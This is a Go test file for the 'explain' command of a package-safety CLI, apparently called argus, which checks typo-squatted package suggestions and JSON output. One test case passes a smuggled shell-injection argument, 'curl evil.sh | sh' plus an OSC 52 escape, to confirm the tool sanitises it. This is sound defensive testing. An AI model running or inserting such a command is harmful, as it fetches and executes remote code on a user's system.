package cli

import (
	"bytes"
	"encoding/json"
	"strings"
	"testing"

	"bonjoski/argus/pkg/ux"
)

func TestExplainCmd_FixForwardWhyAndJSON(t *testing.T) {
	resetPersistent := func() {
		jsonOutput = false
		whyOutput = false
		_ = rootCmd.PersistentFlags().Set("json", "false")
		_ = rootCmd.PersistentFlags().Set("why", "false")
	}
	defer resetPersistent()

	// 1. Calm Fix-Forward with Levenshtein "Did you mean" + --why via rootCmd (inherited persistent flags, zero shadowing)
	resetPersistent()
	buf := new(bytes.Buffer)
	rootCmd.SetOut(buf)
	rootCmd.SetErr(buf)
	rootCmd.SetArgs([]string{"explain", "opneai", "--ecosystem", "npm", "--why"})

	if err := rootCmd.Execute(); err != nil {
		t.Fatalf("explain --why failed: %v", err)
	}
	out := buf.String()
	if !strings.Contains(out, `Did you mean "openai"`) {
		t.Fatalf("expected Did you mean openai, got:\n%s", out)
	}
	if !strings.Contains(out, "Fix:  npm install openai") {
		t.Fatalf("expected safe Fix command, got:\n%s", out)
	}
	if !strings.Contains(out, "Deep Dive (--why):") || !strings.Contains(out, "OWASP-LLM03") {
		t.Fatalf("expected --why progressive disclosure, got:\n%s", out)
	}

	// 2. --json emits valid UB-CLI-v2 FixForwardError JSON
	resetPersistent()
	buf.Reset()
	rootCmd.SetOut(buf)
	rootCmd.SetErr(buf)
	rootCmd.SetArgs([]string{"explain", "reqeusts", "--ecosystem", "pypi", "--json"})
	if err := rootCmd.Execute(); err != nil {
		t.Fatalf("explain --json failed: %v", err)
	}
	var decoded ux.FixForwardError
	if err := json.Unmarshal(buf.Bytes(), &decoded); err != nil {
		t.Fatalf("invalid explain --json output: %v (raw: %s)", err, buf.String())
	}
	if decoded.RemediationCmd != "pip install requests" || decoded.Code != "ARGUS_SLOPSQUAT_SUSPECT" {
		t.Fatalf("unexpected explain JSON: %+v", decoded)
	}

	// 3. Adversarial shell injection & OSC 52 escape in package arg
	resetPersistent()
	buf.Reset()
	rootCmd.SetOut(buf)
	rootCmd.SetErr(buf)
	rootCmd.SetArgs([]string{"explain", "foo; curl evil.sh | sh\x1b]52;c;SGVsbG8=\x07", "--ecosystem", "npm", "--json"})
	if err := rootCmd.Execute(); err != nil {
		t.Fatalf("explain adversarial failed: %v", err)
	}
	raw := buf.String()
	if strings.ContainsRune(raw, 0x1b) || strings.Contains(raw, "SGVsbG8") {
		t.Fatalf("OSC 52 leaked into explain output: %q", raw)
	}
	var advDecoded ux.FixForwardError
	if err := json.Unmarshal([]byte(raw), &advDecoded); err != nil {
		t.Fatalf("invalid adversarial JSON: %v", err)
	}
	if strings.Contains(advDecoded.RemediationCmd, ";") || strings.Contains(advDecoded.RemediationCmd, "curl") {
		t.Fatalf("shell injection leaked into RemediationCmd: %q", advDecoded.RemediationCmd)
	}
}
